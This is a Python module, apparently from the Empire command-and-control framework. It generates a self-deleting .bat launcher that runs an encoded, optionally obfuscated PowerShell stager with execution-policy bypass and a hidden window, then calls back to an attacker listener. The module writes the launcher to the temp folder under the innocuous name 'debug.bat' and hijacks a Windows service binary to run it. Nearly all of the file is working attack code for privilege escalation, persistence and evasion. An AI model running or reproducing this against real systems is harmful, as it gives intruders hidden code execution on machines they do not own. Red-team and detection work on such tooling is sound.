from empire.server.core.db.base import SessionLocal
from empire.server.core.exceptions import (
    ModuleValidationException,
    StagerGenerationException,
)
from empire.server.core.module_context import ModuleContext
from empire.server.core.module_models import ModuleResult
from empire.server.core.transport import Carrier
from empire.server.listeners.pivot.base import PIVOT_LISTENER_MODULES

MAX_BAT_LAUNCHER_CHARS = 8192


def _bat_launcher(  # noqa: PLR0913
    main_menu,
    listener_name,
    *,
    language="powershell",
    delete=True,
    obfuscate=False,
    obfuscation_command=r"Token\All\1",
    bypasses="",
):
    """Build a .bat launcher: ``start /B <one-liner>``, self-deleting if ``delete``."""
    with SessionLocal() as db:
        listener = main_menu.listenersv2.get_by_name(db, listener_name)
        host = listener.options["Host"]["Value"]
        listener_module = listener.module

    if not host:
        raise StagerGenerationException("Error in launcher command generation.")

    stagergen = main_menu.stagergenv2
    launcher = ""
    # A pivot child gets the same one-liners; they stage it through the parent.
    if listener_module == "http" or listener_module in PIVOT_LISTENER_MODULES:
        if language == "powershell":
            launcher = stagergen.generate_launcher(
                listener_name=listener_name,
                language="powershell",
                encode=True,
                obfuscate=obfuscate,
                obfuscation_command=obfuscation_command,
                bypasses=bypasses,
            )
        elif language in ["csharp", "ironpython"]:
            oneliner = stagergen.generate_launcher(
                listener_name,
                language=language,
                carrier=Carrier.POWERSHELL_ENC,
                obfuscate=obfuscate,
                obfuscation_command=obfuscation_command,
                bypasses=bypasses,
            )
            launcher = (
                f"powershell.exe -nop -ep bypass -w 1 -enc {oneliner.split('-enc ')[1]}"
            )
        elif language == "go":
            launcher = stagergen.generate_go_exe_oneliner(
                language=language,
                obfuscate=obfuscate,
                obfuscation_command=obfuscation_command,
                encode=True,
                listener_name=listener_name,
                bypasses=bypasses,
            )
    elif language == "powershell":
        launcher = stagergen.generate_launcher(
            listener_name=listener_name,
            language="powershell",
            encode=True,
            obfuscate=obfuscate,
            obfuscation_command=obfuscation_command,
            bypasses=bypasses,
        )
    else:
        raise StagerGenerationException(
            f"launcher_bat does not support Language={language} with a "
            f"{listener_module} listener."
        )

    if len(launcher) > MAX_BAT_LAUNCHER_CHARS:
        raise StagerGenerationException(
            "Launcher code is greater than 8192 characters."
        )

    code = f"@echo off\nstart /B {launcher}"
    if delete:
        code += '\ntimeout /t 1 > nul\ndel "%~f0"'
    return code


class Module:
    @staticmethod
    def generate(context: ModuleContext) -> ModuleResult:
        params = context.params
        service_name = params["ServiceName"]

        # # get just the code needed for the specified function
        # script = helpers.generate_dynamic_powershell_script(moduleCode, "Write-ServiceEXECMD")

        # generate the .bat launcher code to write out to the specified location
        launcher_code = _bat_launcher(
            context.main_menu,
            params["Listener"],
            delete=params["Delete"],
            obfuscate=params["Obfuscate"],
            obfuscation_command=params["ObfuscateCommand"],
            bypasses=params["Bypasses"],
        )

        # PowerShell code to write the launcher.bat out
        script_end = ';$tempLoc = "$env:temp\\debug.bat"'
        script_end += '\n$batCode = @"\n' + launcher_code + '"@\n'
        script_end += "$batCode | Out-File -Encoding ASCII $tempLoc ;\n"
        script_end += '"Launcher bat written to $tempLoc `n";\n'

        if launcher_code == "":
            raise ModuleValidationException("Error in launcher .bat generation.")

        script_end += (
            '\nInstall-ServiceBinary -ServiceName "'
            + str(service_name)
            + '" -Command "C:\\Windows\\System32\\cmd.exe /C $tempLoc"'
        )

        return context.finish(script_end)
